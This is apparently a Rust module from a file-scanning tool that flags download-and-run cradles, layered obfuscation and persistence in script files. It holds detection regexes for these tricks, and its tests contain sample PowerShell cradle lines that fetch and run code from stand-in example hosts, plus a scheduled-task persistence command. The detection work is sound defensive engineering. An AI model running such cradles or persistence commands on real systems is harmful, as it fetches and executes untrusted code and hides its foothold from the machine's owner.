//! Triage for script files: PowerShell, JavaScript, VBA/VBS, HTA, batch.
//!
//! Counts the building blocks of download-and-run cradles and of layered
//! obfuscation, and reports the combinations.

use crate::finding::Out;
use crate::severity::Severity::{Info, Low, Med};
use regex::bytes::{Regex, RegexBuilder};
use std::borrow::Cow;
use std::sync::LazyLock;

const CHECK: &str = "script";

fn re(pattern: &str) -> Regex {
    RegexBuilder::new(pattern)
        .case_insensitive(true)
        .unicode(false)
        .build()
        .expect("script pattern")
}

struct Patterns {
    iex: Regex,
    enc: Regex,
    charcode: Regex,
    b64: Regex,
    web: Regex,
    persist: Regex,
}

static PATTERNS: LazyLock<Patterns> = LazyLock::new(|| Patterns {
    iex: re(r"invoke-expression|\biex\b|eval\s*\("),
    enc: re(r"-enc(odedcommand)?\b|frombase64string"),
    charcode: re(r"\[char\]|chr[wb]?\s*\(|\\x[0-9a-f]{2}|%[0-9a-f]{2}|fromcharcode"),
    b64: re(r"[a-z0-9+/]{40,}={0,2}"),
    web: re(
        r"downloadstring|downloadfile|net\.webclient|xmlhttp|winhttp|invoke-webrequest|start-bitstransfer",
    ),
    persist: re(r"schtasks|registertask|startup|runonce|currentversion\\+run"),
});

/// Share of bytes that are printable ASCII or common whitespace.
pub fn text_ratio(data: &[u8]) -> f64 {
    let printable = data
        .iter()
        .filter(|&&b| (32..127).contains(&b) || matches!(b, 9 | 10 | 13))
        .count();
    printable as f64 / data.len().max(1) as f64
}

/// A UTF-16LE text file (BOM, or ASCII in every other byte) as plain bytes.
fn utf16_text(data: &[u8]) -> Option<Vec<u8>> {
    let body = data.strip_prefix(&[0xff, 0xfe])?;
    Some(
        body.as_chunks::<2>()
            .0
            .iter()
            .map(|c| if c[1] == 0 { c[0] } else { b'?' })
            .collect(),
    )
}

pub fn script_kind(extension: &str) -> &'static str {
    match extension.to_ascii_lowercase().as_str() {
        "ps1" => "ps1",
        "psm1" => "psm1",
        "js" => "js",
        "jse" => "jse",
        "vba" => "vba",
        "vbs" => "vbs",
        "vbe" => "vbe",
        "wsf" => "wsf",
        "hta" => "hta",
        "bat" => "bat",
        "cmd" => "cmd",
        "py" => "py",
        _ => "text",
    }
}

/// True when the file reads as text (and so is worth script triage).
pub fn is_text(data: &[u8]) -> bool {
    !data.is_empty()
        && (text_ratio(data) >= 0.7 || utf16_text(data).is_some_and(|t| text_ratio(&t) >= 0.7))
}

/// The file as text, and whether it was UTF-16LE: then the text is without
/// the byte order mark and the zero bytes. `None` for a file that is not text.
pub fn as_text(data: &[u8]) -> Option<(Cow<'_, [u8]>, bool)> {
    if text_ratio(data) >= 0.7 {
        Some((Cow::Borrowed(data), false))
    } else {
        utf16_text(data)
            .filter(|t| text_ratio(t) >= 0.7)
            .map(|t| (Cow::Owned(t), true))
    }
}

pub fn check(data: &[u8], extension: &str, out: &mut Out) {
    let Some((text, wide)) = as_text(data) else {
        return;
    };
    let text: &[u8] = &text;
    let p = &*PATTERNS;
    let count = |r: &Regex| r.find_iter(text).count();
    let (iex, enc, charcode, b64, web, persist) = (
        count(&p.iex),
        count(&p.enc),
        count(&p.charcode),
        count(&p.b64),
        count(&p.web),
        count(&p.persist),
    );
    // Where the first of each building block is in the file. UTF-16LE text
    // was read without its byte order mark and its zero bytes.
    let at = |out: &mut Out, blocks: &[(&str, &Regex)]| {
        for (name, regex) in blocks {
            if let Some(m) = regex.find(text) {
                if wide {
                    out.at_wide(name, 2 + 2 * m.start(), 2 * m.len());
                } else {
                    out.at(name, m.start(), m.len());
                }
            }
        }
    };
    let (b_iex, b_enc, b_charcode, b_b64, b_web, b_persist) = (
        ("runs text as code", &p.iex),
        ("encoded command", &p.enc),
        ("character codes", &p.charcode),
        ("base64 run", &p.b64),
        ("download", &p.web),
        ("persistence", &p.persist),
    );
    let kind = script_kind(extension);
    if kind == "text" && iex + enc + charcode + b64 + web + persist == 0 {
        return; // plain text with nothing script-like: stay quiet
    }
    out.add(
        Info,
        "script-profile",
        CHECK,
        // No size here: the text identifies the finding in a baseline.
        format!(
            "script triage: {kind} — iex:{iex} enc:{enc} charcode:{charcode} b64:{b64} web:{web} persist:{persist}"
        ),
    );
    at(out, &[b_iex, b_enc, b_charcode, b_b64, b_web, b_persist]);
    if (b64 > 0 && iex > 0) || (enc > 0 && iex > 0) {
        out.add(
            Med,
            "script-cradle",
            CHECK,
            "script cradle: base64/encoded content + Invoke-Expression or eval",
        );
        at(out, &[b_iex, b_enc, b_b64]);
    }
    if web > 0 && (iex > 0 || b64 > 0) {
        out.add(
            Med,
            "script-downloader",
            CHECK,
            "script downloader: download + execution",
        );
        at(out, &[b_web, b_iex, b_b64]);
    }
    if persist > 0 && (web > 0 || iex > 0) {
        out.add(
            Low,
            "script-persistence",
            CHECK,
            "script sets up persistence (scheduled task, Run key or Startup) alongside fetch or execution",
        );
        at(out, &[b_persist, b_web, b_iex]);
    }
    let score =
        2 * iex.min(1) + 2 * enc.min(1) + (charcode / 5).min(2) + (b64 / 3).min(2) + web.min(1);
    if score >= 4 {
        out.add(
            Low,
            "script-obfuscation",
            CHECK,
            format!("script obfuscation score {score}/9 — layered obfuscation present"),
        );
    } else if score >= 2 {
        out.add(
            Info,
            "script-obfuscation",
            CHECK,
            format!("script obfuscation score {score}/9"),
        );
    }
    if score >= 2 {
        at(out, &[b_iex, b_enc, b_charcode, b_b64, b_web]);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn findings_note_where_each_building_block_is() {
        let text = "$c = New-Object Net.WebClient\nIEX ($c.DownloadString('http://x.example/a'))\n";
        let spots = |data: &[u8]| -> Vec<(String, usize, usize, bool)> {
            let mut out = Out::default();
            check(data, "ps1", &mut out);
            let f = out
                .findings
                .iter()
                .find(|f| f.category == "script-downloader")
                .expect("a downloader");
            f.evidence
                .as_deref()
                .expect("places")
                .spots
                .iter()
                .map(|s| (s.part.clone(), s.offset, s.len, s.wide))
                .collect()
        };
        assert_eq!(
            spots(text.as_bytes()),
            [
                ("download".to_string(), 16, 13, false),
                ("runs text as code".to_string(), 30, 3, false),
            ]
        );
        assert_eq!(&text.as_bytes()[16..29], b"Net.WebClient");
        assert_eq!(&text.as_bytes()[30..33], b"IEX");

        // UTF-16LE with a byte order mark: offsets and lengths are the file's.
        let mut wide = vec![0xff, 0xfe];
        wide.extend(text.encode_utf16().flat_map(u16::to_le_bytes));
        assert_eq!(
            spots(&wide),
            [
                ("download".to_string(), 34, 26, true),
                ("runs text as code".to_string(), 62, 6, true),
            ]
        );
        assert_eq!(&wide[62..68], b"I\0E\0X\0");
    }

    fn run(text: &str, ext: &str) -> Vec<(String, String)> {
        let mut out = Out::default();
        check(text.as_bytes(), ext, &mut out);
        out.findings
            .into_iter()
            .map(|f| (f.severity.to_string(), f.category))
            .collect()
    }

    fn has(found: &[(String, String)], sev: &str, cat: &str) -> bool {
        found.iter().any(|(s, c)| s == sev && c == cat)
    }

    #[test]
    fn encoded_cradle_and_downloader() {
        let blob = "QUJD".repeat(12);
        let ps = format!(
            "$c = New-Object Net.WebClient\n$d = $c.DownloadString('http://updates.example.test/a')\n\
             IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{blob}')))\n"
        );
        let found = run(&ps, "ps1");
        assert!(has(&found, "MED", "script-cradle"), "{found:?}");
        assert!(has(&found, "MED", "script-downloader"), "{found:?}");
        assert!(has(&found, "LOW", "script-obfuscation"), "{found:?}");
    }

    #[test]
    fn plain_script_is_only_profiled() {
        let found = run(
            "Write-Host 'backup finished'\nGet-ChildItem C:\\Logs\n",
            "ps1",
        );
        assert_eq!(found.len(), 1);
        assert!(has(&found, "INFO", "script-profile"));
    }

    #[test]
    fn prose_is_ignored() {
        assert!(run("meeting notes: ship the release on Tuesday\n", "txt").is_empty());
    }

    #[test]
    fn binary_is_ignored() {
        let mut out = Out::default();
        check(
            &[0u8, 159, 146, 150, 1, 2, 3, 200, 201, 202],
            "js",
            &mut out,
        );
        assert!(out.findings.is_empty());
    }

    #[test]
    fn utf16_scripts_are_read() {
        let ps = "iex (New-Object Net.WebClient).DownloadString('http://a.example.test')";
        let mut data = vec![0xff, 0xfe];
        data.extend(ps.encode_utf16().flat_map(u16::to_le_bytes));
        let mut out = Out::default();
        check(&data, "ps1", &mut out);
        assert!(
            out.findings
                .iter()
                .any(|f| f.category == "script-downloader")
        );
    }

    #[test]
    fn persistence_alongside_execution() {
        let bat = "schtasks /create /tn upd /tr \"powershell -enc AAAA\" /sc onlogon\r\npowershell iex $x\r\n";
        let found = run(bat, "bat");
        assert!(has(&found, "LOW", "script-persistence"), "{found:?}");
    }
}
